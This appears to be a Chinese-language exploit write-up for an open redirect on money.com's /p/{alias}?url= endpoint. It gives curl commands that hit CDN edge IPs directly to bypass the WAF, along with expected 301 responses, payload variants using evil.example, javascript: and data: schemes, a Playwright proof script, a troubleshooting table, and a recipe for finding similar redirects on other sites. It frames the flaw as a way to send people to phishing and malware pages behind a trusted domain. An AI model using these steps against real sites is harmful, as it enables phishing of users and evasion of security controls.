# money.com `/p/{任意 alias}?url=` 未鉴权开放重定向（301 Location 原样回写）

## 0. 一句话
affiliate 跳转端点 `/p/{company_alias}?url=` **不做任何目标校验**：无域名白名单、无 scheme 校验，alias 段也不校验存在性。
只要请求头 `Accept: text/html`（浏览器默认即可），服务端直接 `301`，`Location` 逐字节等于用户传入的 `url`。
→ 可以用可信主域发起的钓鱼/跳板跳转（medium）。真实 Chromium 端到端已实测落地外部域。

> 边界先说清：`Location:` 里的 `javascript:` / `data:` 现代浏览器**不执行**，
> 本条**不构成 output encoding / output encoding validation**，影响面限于“以 target 域名义跳到你指定的站点”。

## 0.1 堆栈指纹（用来和同域其它入口区分）
```http
server: nginx/1.15.8 + Phusion Passenger 6.0.2
x-powered-by: Phusion Passenger 6.0.1
```
即 `/p/` 由 **Passenger/Rails 边缘渲染层**处理，与 Element CMS 的 SSR 服务、WordPress VIP（`/wp-json/`）是**三套不同的栈**。
所以：本端点不影响也不代表 WP/Element 侧的行为；反过来 WP 侧被 WAF/挑战挡住时，本端点仍可能通。

---

## 1. 前置条件
1. 目标存在 affiliate/短链式跳转路由 `/p/{alias}?url=`（Element CMS 前台，路由形如 `/p/<company-alias>`）。
2. **必须**带 `Accept: text/html`（浏览器默认值）才走 301 分支；不带 head 或 `Accept: */*` 时走 JSON 分支。
3. 无需任何 Cookie / 会话 / Token / Referer。
4. 通道：CloudFront 边缘直连（`--resolve`）或真实 Cloudflare 链路均可。

## 2. 请求

### 2.1 直连边缘（源站/CDN 边缘，绕过前置 WAF 层）
```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  --resolve money.com:443:<CF_EDGE_IP> \
  -H 'Accept: text/html' \
  'https://money.com/p/<ANY_ALIAS>?url=https%3A%2F%2Fevil.example%2Fx'
```
> `--resolve` 用来固定 SNI 与 Host，保持两者一致；本机开了代理必须 `--noproxy '*'`，
> 否则流量会被拉回前置 CDN 层（可能撞挑战/被改写）。
> 边缘 IP 会轮换，仅作示例，打新环境先自行解析。

期望：
```http
HTTP/2 301
location: https://evil.example/x
x-tracking: true
cache-control: no-cache
server: nginx/1.15.8 + Phusion Passenger 6.0.2
```

### 2.2 经公网 CDN（正常链路）
同一条 URL 直接请求 `https://money.com/...`（client → Cloudflare → CloudFront → 源站）：
```http
HTTP/2 301
location: https://example.org/x
cf-cache-status: DYNAMIC
cache-control: no-cache
x-tracking: true
```
`cf-cache-status: DYNAMIC` + `no-cache` ⇒ 跳转不被边缘缓存，同一链接可反复投递，不会因缓存失效。

### 2.3 分支对照（**最容易踩的坑**）
```bash
# 默认 Accept（*/*）→ 200 JSON，不是 301
curl -sS --noproxy '*' --resolve money.com:443:<CF_EDGE_IP> \
  'https://money.com/p/<ANY_ALIAS>?url=https%3A%2F%2Fevil.example%2Fx'
# {"location":"https://evil.example/x"}
```
只测 JSON 分支会误以为“只是回显一个字段”；必须加 `Accept: text/html` 才能看到 301 落值。

### 2.4 真实浏览器端到端（终局判据）
用 Playwright + 系统 Chromium 打开同一条 URL（真实 DNS / 平台记录代理，无需 `--host-resolver-rules`）：

```python
from playwright.sync_api import sync_playwright
u = "https://money.com/p/zzmk21368?url=https://example.com/zz21368-e2e"
with sync_playwright() as p:
    b = p.chromium.launch(headless=True, executable_path="/usr/bin/chromium-browser")
    pg = b.new_page()
    pg.goto(u, wait_until="domcontentloaded")
    print(pg.url, pg.title())   # → https://example.com/zz21368-e2e  Example Domain
```

判据：`page.url()` 已等于外部域 URL 且 `page.title()` 是目标站标题（本环境实测 `"Example Domain"`），
请求序列为 `money.com/p/...?url=... → example.com/...`。这一步证明“服务端 301 + 浏览器真实跟随”整链成立，
不是 curl 层的假象；同时说明 CSP/前端脚本没有在中间拦下跳转。

## 3. 判据（四条，逐条对应一个“没有校验”）
| # | 变化点 | 期望回显 | 证明什么 |
|---|---|---|---|
| A | `url=` 换成任意外域 `https://evil.example/x` | `301 location: https://evil.example/x` | 外域目标被原样写入，服务端不做白名单 |
| B | `alias` 换成不存在的随机串（如 `zzz-nonexistent`） | 仍 `301` 且 Location 照旧 | alias 段不校验存在性 → 无法用 alias 名单做缓解 |
| C | `url=%2F%2Fevil.example%2Fx`（协议相对） | `301 location: //evil.example/x` | 原样回写，不做规范化/拼接 |
| D | `url=javascript%3Aalert(1)`、`url=data%3Atext%2Fhtml%2C...` | `301 location: javascript:alert(1)` / `data:text/html,...` | scheme 也不校验（但浏览器不执行，见 §0 边界） |

补充观测（同一端点，2026-11-12 复测）：
- `url=%2Frel` → `301 location: https://money.com/rel`（相对路径被服务端补全为主域绝对地址，仍不可跳外域）。
- `url=%0d%0a...` → CR/LF 被规范化剥离，**不能**做响应头拆分（无 CRLF injection）。
- `url=javascript:alert(document.domain)` → Chrome 侧 `ERR_ABORTED`，canary 未执行，进一步印证 §0 边界。

另外做一次**负面对照**：不带 `url` 参数 → `301 location: https://money.com`（默认回主站），
说明跳转逻辑本身是正常的，A–D 的差异来自参数未校验而非通用行为。
负面对照在浏览器侧同样成立：`final_url = https://money.com/`。

## 4. 影响与利用定位
- 可用 `https://money.com/p/<alias>?url=<目标>` 形式的**可信域链接**把人跳到任意站（钓鱼落地页、仿冒登录、恶意下载页）。
- `x-tracking: true` 说明该链路还带跟踪参数，投递时更难被用户/邮件网关当成可疑短链。
- 不能用于获取 localStorage/cookie：这是纯 301，没有脚本执行面。要脚本执行请走另一条路（见 §6）。

## 5. 失败常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 200 + `{"location":"..."}` | 没带 `Accept: text/html`，走了 JSON 分支 | 补 Accept 头 |
| 302/301 跳到主站首页 | 漏了 `url` 参数 | 补 `url=` |
| 403 / HTML 挑战页 | 本机代理把流量拉回前置 CDN 层 | 加 `--noproxy '*'`（+ `--resolve` 固定边缘） |
| 证书 / SNI 报错 | `--resolve` 的域名与 URL 里的域名不一致（含端口陷阱：URL 不带端口会逃逸到真实 DNS） | 域名、端口、`--resolve` 三者严格一致 |
| 301 但 Location 被改写/加了参数 | 命中的是别的跳转路由（如 `/pr/{pcu}`） | 核对路径前缀，`/p/` 与 `/pr/` 是两套模板 |
| alias 报 404 | 该环境对不存在的 alias 做了存在性校验 | 说明 B 判据不成立，改用真实 alias（但 A 判据仍成立即为开放重定向） |
| 浏览器停在 money.com 首页 | 浏览器没带 `Accept: text/html`（少见）或 URL 里 url 参数丢失/被编码两次 | 打印 page.url + 抓请求序列确认参数真的发出了 |

## 6. 与同域其它跳转入口的区别（别混用）
| 入口 | 行为 | 类别 |
|---|---|---|
| `/p/{alias}?url=`（**本条**） | `301 Location` 原样回写 | open redirect |
| `/pr/{pcu}?url=`（见 kb#614） | `200 text/html`，`url` 未转义拼进内联 script 的字符串字面量 | 反射输出编码缺失 → 内联脚本执行 / document.write 任意 iframe |

两者在同一个主域、参数名都叫 `url`，但**响应类型完全不同**：
一个走 301 跳转（无 body）、一个走 200 模板渲染（有 body）。
复现时先用 `-D -` 看状态码与 `Content-Type` 定位是哪一套，再决定用哪条判据。

## 7. 同类目标的通用找法
1. 在官网/营销站上枚举跳转类路由：`/p/`、`/pr/`、`/jump`、`/redirect`、`/out`、`/go`、`/link`、`/aff`、`/r/`，参数名常见 `url`/`u`/`to`/`target`/`redirect`/`next`。
2. 每个候选**同时**用两组请求头测：`Accept: text/html` 与默认 `*/*` —— 很多实现按 Accept 分流（HTML 302/301、JSON 回显），只测一组会漏。
3. 三步判定：① 外域 `url` 是否原样进 `Location`；② alias/id 段换成不存在的值是否仍跳（有无名单可缓解）；③ scheme 是否也放过（`//`、`javascript:`、`data:`）。
4. 一定要做负面对照（无参数 / 主站自身 URL），排除“通配跳转”误判。
5. 最后用真浏览器跟一次，把 `final_url` / `title` 记成证据 —— 只凭 curl 的 `Location` 头在某些评审口径里还不够。
